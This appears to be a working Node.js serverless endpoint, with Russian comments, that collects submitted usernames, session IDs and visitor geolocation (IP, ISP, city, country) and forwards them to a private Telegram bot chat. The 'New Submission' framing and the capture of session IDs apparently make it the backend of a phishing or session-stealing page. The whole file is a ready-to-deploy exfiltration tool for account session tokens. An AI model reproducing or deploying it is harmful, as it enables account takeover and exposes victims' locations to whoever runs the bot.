const fetch = require('node-fetch');
const FormData = require('form-data');
const fs = require('fs');

module.exports = async (req, res) => {
  if (req.method !== 'POST') {
    return res.status(405).json({ error: 'Only POST allowed' });
  }

  try {
    const { username, sessionId, lang, locationData = {} } = req.body;

    const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (!BOT_TOKEN || !CHAT_ID) {
      return res.status(500).json({ error: 'Server config missing' });
    }

    let message = `🎯 New Submission (${lang || 'en'})\n\n` +
                  `👤 Username: ${username || 'Unknown'}\n` +
                  `🔑 Session ID: ${sessionId || 'Unknown'}\n\n` +
                  `📍 Location Info:\n` +
                  `${locationData.flag || '🏳️'} Country: ${locationData.country || 'Unknown'}\n` +
                  `🏙️ City: ${locationData.city || 'Unknown'}, ${locationData.region || 'Unknown'}\n` +
                  `🌐 IP: ${locationData.ip || 'Unknown'}\n` +
                  `🔌 ISP: ${locationData.isp || 'Unknown'}`;

    if (message.length > 4000) {
      // Создаём temp txt
      const filename = `submission_${Date.now()}.txt`;
      const tempFilePath = `/tmp/${filename}`;
      fs.writeFileSync(tempFilePath, message, 'utf8');

      const formData = new FormData();
      formData.append('chat_id', CHAT_ID);
      formData.append('document', fs.createReadStream(tempFilePath), filename);  // Добавлен filename!
      formData.append('caption', `${locationData.flag || '🏳️'} New Submission\n👤 ${username}\n🌐 ${locationData.ip || 'Unknown'} (${locationData.country || 'Unknown'})`);

      const tgResponse = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendDocument`, {
        method: 'POST',
        body: formData
      });

      // Лог полного ответа TG на ошибку
      if (!tgResponse.ok) {
        const errorBody = await tgResponse.text();
        console.error('TG sendDocument error body:', errorBody);
        throw new Error(`TG sendDocument failed: ${tgResponse.status} - ${errorBody}`);
      }

      // Удаляем temp файл
      fs.unlinkSync(tempFilePath);
    } else {
      const tgResponse = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: CHAT_ID, text: message })
      });

      if (!tgResponse.ok) {
        const errorBody = await tgResponse.text();
        console.error('TG sendMessage error body:', errorBody);
        throw new Error(`TG sendMessage failed: ${tgResponse.status} - ${errorBody}`);
      }
    }

    return res.status(200).json({ success: true, message: 'Sent to TG!' });
  } catch (error) {
    console.error('Full error:', error);
    return res.status(500).json({ success: false, error: error.message });
  }
};
